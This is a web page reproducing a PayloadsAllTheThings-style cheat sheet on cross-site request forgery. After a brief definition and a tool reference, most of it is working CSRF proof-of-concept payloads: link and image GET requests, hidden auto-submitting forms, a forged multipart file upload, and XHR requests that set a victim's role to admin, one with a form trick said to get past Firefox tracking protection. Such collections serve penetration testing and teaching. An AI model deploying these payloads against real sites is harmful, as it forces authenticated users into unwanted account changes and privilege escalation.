# Cross-Site Request Forgery

Source page: https://hexbrainai.com/payloads/Cross-Site%20Request%20Forgery

## Overview

> Cross-Site Request Forgery (CSRF/XSRF) is an attack that forces an end user to execute unwanted actions on a web application in which they're currently authenticated. CSRF attacks specifically target state-changing requests, not theft of data, since the attacker has no way to see the response to the forged request. - OWASP

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#cross-site-request-forgery

## Tools

- 0xInfection/XSRFProbe - The Prime Cross Site Request Forgery Audit and Exploitation Toolkit.

Sources:
- https://github.com/0xInfection/XSRFProbe
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#tools

## Methodology

[image
: CSRF_cheatsheet
]

When you are logged in to a certain site, you typically have a session. The identifier of that session is stored in a cookie in your browser, and is sent with every request to that site. Even if some other site triggers a request, the cookie is sent along with the request and the request is handled as if the logged in user performed it.

Sources:
- https://raw.githubusercontent.com/swisskyrepo/PayloadsAllTheThings/master/Cross-Site%20Request%20Forgery/Images/CSRF-CheatSheet.png
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#methodology

## Methodology > HTML GET - Requiring User Interaction

html
Copy

```
<a href="http://www.example.com/api/setusername?username=CSRFd">Click Me</a>
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#html-get---requiring-user-interaction

## Methodology > HTML GET - No User Interaction

html
Copy

```
<img src="http://www.example.com/api/setusername?username=CSRFd">
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#html-get---no-user-interaction

## Methodology > HTML POST - Requiring User Interaction

html
4 lines
Copy

```
<form action="http://www.example.com/api/setusername" enctype="text/plain" method="POST">
 <input name="username" type="hidden" value="CSRFd" />
 <input type="submit" value="Submit Request" />
</form>
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#html-post---requiring-user-interaction

## Methodology > HTML POST - AutoSubmit - No User Interaction

html
8 lines
Copy

```
<form id="autosubmit" action="http://www.example.com/api/setusername" enctype="text/plain" method="POST">
 <input name="username" type="hidden" value="CSRFd" />
 <input type="submit" value="Submit Request" />
</form>
 
<script>
 document.getElementById("autosubmit").submit();
</script>
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#html-post---autosubmit---no-user-interaction

## Methodology > HTML POST - multipart/form-data With File Upload - Requiring User Interaction

html
16 lines
Copy

```
<script>
function launch(){
    const dT = new DataTransfer();
    const file = new File( [ "CSRF-filecontent" ], "CSRF-filename" );
    dT.items.add( file );
    document.xss[0].files = dT.files;

    document.xss.submit()
}
</script>

<form style="display: none" name="xss" method="post" action="<target>" enctype="multipart/form-data">
<input id="file" type="file" name="file"/>
<input type="submit" name="" value="" size="0" />
</form>
<button value="button" onclick="launch()">Submit Request</button>
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#html-post---multipartform-data-with-file-upload---requiring-user-interaction

## Methodology > JSON GET - Simple Request

html
5 lines
Copy

```
<script>
var xhr = new XMLHttpRequest();
xhr.open("GET", "http://www.example.com/api/currentuser");
xhr.send();
</script>
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#json-get---simple-request

## Methodology > JSON POST - Simple Request

With XHR :

html
10 lines
Copy

```
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "http://www.example.com/api/setrole");
//application/json is not allowed in a simple request. text/plain is the default
xhr.setRequestHeader("Content-Type", "text/plain");
//You will probably want to also try one or both of these
//xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
//xhr.setRequestHeader("Content-Type", "multipart/form-data");
xhr.send('{"role":admin}');
</script>
```

With autosubmit send form, which bypasses certain browser protections such as the Standard option of
Enhanced Tracking Protection
in Firefox browser :

html
7 lines
Copy

```
<form id="CSRF_POC" action="www.example.com/api/setrole" enctype="text/plain" method="POST">
// this input will send : {"role":admin,"other":"="}
 <input type="hidden" name='{"role":admin, "other":"'  value='"}' />
</form>
<script>
 document.getElementById("CSRF_POC").submit();
</script>
```

Sources:
- https://support.mozilla.org/en-US/kb/enhanced-tracking-protection-firefox-desktop?as=u&utm_source=inproduct#w_standard-enhanced-tracking-protection
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#json-post---simple-request

## Methodology > JSON POST - Complex Request

html
7 lines
Copy

```
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "http://www.example.com/api/setrole");
xhr.withCredentials = true;
xhr.setRequestHeader("Content-Type", "application/json;charset=UTF-8");
xhr.send('{"role":admin}');
</script>
```

Sources:
- https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Cross-Site%20Request%20Forgery/README.md#json-post---complex-request
